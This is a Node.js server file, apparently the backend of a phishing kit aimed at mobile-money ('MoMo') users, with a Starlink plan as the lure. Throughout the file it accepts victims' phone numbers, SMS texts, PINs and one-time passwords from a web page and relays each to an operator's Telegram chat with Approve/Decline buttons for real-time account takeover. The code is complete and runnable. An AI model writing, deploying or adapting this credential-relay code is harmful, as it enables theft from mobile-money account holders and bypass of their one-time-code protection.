/**
 * MoMo + Starlink → Telegram Approval Server
 *
 * Setup:
 * 1. Create a bot with @BotFather → copy the token
 * 2. Message your bot, then open:
 *    https://api.telegram.org/bot<TOKEN>/getUpdates
 *    and copy your chat.id
 * 3. Copy .env.example to .env and fill values
 * 4. npm install && npm start
 * 5. Open http://localhost:3000
 */

require('dotenv').config();
const express = require('express');
const cors = require('cors');
const path = require('path');
const { v4: uuidv4 } = require('uuid');
const TelegramBot = require('node-telegram-bot-api');

const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

if (!BOT_TOKEN || !CHAT_ID) {
  console.error('❌  Set TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID in .env');
  console.error('   Copy .env.example → .env and fill in your values.');
  process.exit(1);
}

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// In-memory store: requestId → { status, type, data, createdAt }
const pending = new Map();

// Polling mode (easiest for local dev). For production, switch to webhook.
const bot = new TelegramBot(BOT_TOKEN, { polling: true });

bot.on('polling_error', (err) => {
  console.error('Telegram polling error:', err.message);
});

/**
 * Send approval request to Telegram with Approve / Decline buttons
 */
async function sendApprovalRequest({ requestId, type, data, selectedPlan }) {
  const lines = [
    `🔐 *MoMo Approval Request*`,
    ``,
    `*Type:* \`${type}\``,
    selectedPlan ? `*Plan:* ${escapeMarkdown(selectedPlan)}` : null,
    ``,
  ].filter(Boolean);

  if (type === 'PHONE') {
    lines.push(`📱 *Phone:* \`${escapeMarkdown(data.phone)}\``);
  } else if (type === 'SMS') {
    lines.push(`📱 *Phone:* \`${escapeMarkdown(data.phone)}\``);
    lines.push(``);
    lines.push(`📩 *SMS message:*`);
    lines.push('```');
    lines.push(truncate(data.sms, 800));
    lines.push('```');
  } else if (type === 'PIN') {
    lines.push(`📱 *Phone:* \`${escapeMarkdown(data.phone)}\``);
    lines.push(`🔑 *PIN:* \`${escapeMarkdown(data.pin)}\``);
  } else if (type === 'OTP') {
    lines.push(`📱 *Phone:* \`${escapeMarkdown(data.phone)}\``);
    lines.push(`🔢 *OTP:* \`${escapeMarkdown(data.otp)}\``);
  }

  lines.push(``);
  lines.push(`ID: \`${requestId.slice(0, 8)}\``);

  const text = lines.join('\n');

  const keyboard = {
    inline_keyboard: [
      [
        { text: '✅ Approve', callback_data: `approve:${requestId}` },
        { text: '❌ Decline', callback_data: `decline:${requestId}` },
      ],
    ],
  };

  try {
    const msg = await bot.sendMessage(CHAT_ID, text, {
      parse_mode: 'Markdown',
      reply_markup: keyboard,
    });
    return msg.message_id;
  } catch (err) {
    console.error('Failed to send Telegram message:', err.message);
    throw err;
  }
}

function escapeMarkdown(str) {
  return String(str || '').replace(/([_*`\[\]])/g, '\\$1');
}

function truncate(str, max) {
  const s = String(str || '');
  return s.length > max ? s.slice(0, max) + '…' : s;
}

/**
 * Handle Approve / Decline button presses
 */
bot.on('callback_query', async (query) => {
  const data = query.data || '';
  const [action, requestId] = data.split(':');

  if (!requestId || !pending.has(requestId)) {
    await bot.answerCallbackQuery(query.id, {
      text: 'Request expired or not found',
      show_alert: true,
    });
    return;
  }

  const entry = pending.get(requestId);

  if (entry.status !== 'pending') {
    await bot.answerCallbackQuery(query.id, {
      text: `Already ${entry.status}`,
      show_alert: false,
    });
    return;
  }

  if (action === 'approve') {
    entry.status = 'approved';
    entry.resolvedAt = Date.now();
    await bot.answerCallbackQuery(query.id, { text: '✅ Approved' });
    await bot.editMessageReplyMarkup(
      { inline_keyboard: [[{ text: '✅ Approved', callback_data: 'done' }]] },
      { chat_id: query.message.chat.id, message_id: query.message.message_id }
    );
    console.log(`[APPROVED] ${entry.type} ${requestId.slice(0, 8)}`);
  } else if (action === 'decline') {
    entry.status = 'declined';
    entry.resolvedAt = Date.now();
    await bot.answerCallbackQuery(query.id, { text: '❌ Declined' });
    await bot.editMessageReplyMarkup(
      { inline_keyboard: [[{ text: '❌ Declined', callback_data: 'done' }]] },
      { chat_id: query.message.chat.id, message_id: query.message.message_id }
    );
    console.log(`[DECLINED] ${entry.type} ${requestId.slice(0, 8)}`);
  }
});

/**
 * POST /api/request
 * Body: { type: 'PHONE'|'SMS'|'PIN'|'OTP', data: {...}, selectedPlan?: string }
 * Returns: { requestId }
 */
app.post('/api/request', async (req, res) => {
  const { type, data, selectedPlan } = req.body || {};

  if (!type || !data) {
    return res.status(400).json({ error: 'type and data required' });
  }

  const allowed = ['PHONE', 'SMS', 'PIN', 'OTP'];
  if (!allowed.includes(type)) {
    return res.status(400).json({ error: 'invalid type' });
  }

  const requestId = uuidv4();

  pending.set(requestId, {
    status: 'pending',
    type,
    data,
    selectedPlan: selectedPlan || null,
    createdAt: Date.now(),
  });

  // Auto-expire after 10 minutes
  setTimeout(() => {
    const e = pending.get(requestId);
    if (e && e.status === 'pending') {
      e.status = 'expired';
    }
  }, 10 * 60 * 1000);

  try {
    await sendApprovalRequest({ requestId, type, data, selectedPlan });
    console.log(`[SENT] ${type} → Telegram (${requestId.slice(0, 8)})`);
    res.json({ requestId });
  } catch (err) {
    pending.delete(requestId);
    res.status(500).json({ error: 'Failed to send Telegram message', detail: err.message });
  }
});

/**
 * GET /api/status/:requestId
 * Returns: { status: 'pending'|'approved'|'declined'|'expired' }
 */
app.get('/api/status/:requestId', (req, res) => {
  const entry = pending.get(req.params.requestId);
  if (!entry) {
    return res.status(404).json({ status: 'not_found' });
  }
  res.json({ status: entry.status, type: entry.type });
});

/**
 * Health check
 */
app.get('/api/health', (req, res) => {
  res.json({ ok: true, pending: pending.size });
});

app.listen(PORT, () => {
  console.log('');
  console.log('🚀  MoMo Telegram Approval Server');
  console.log(`   Open  →  http://localhost:${PORT}`);
  console.log(`   Chat  →  ${CHAT_ID}`);
  console.log('');
  console.log('Waiting for approval requests…');
});
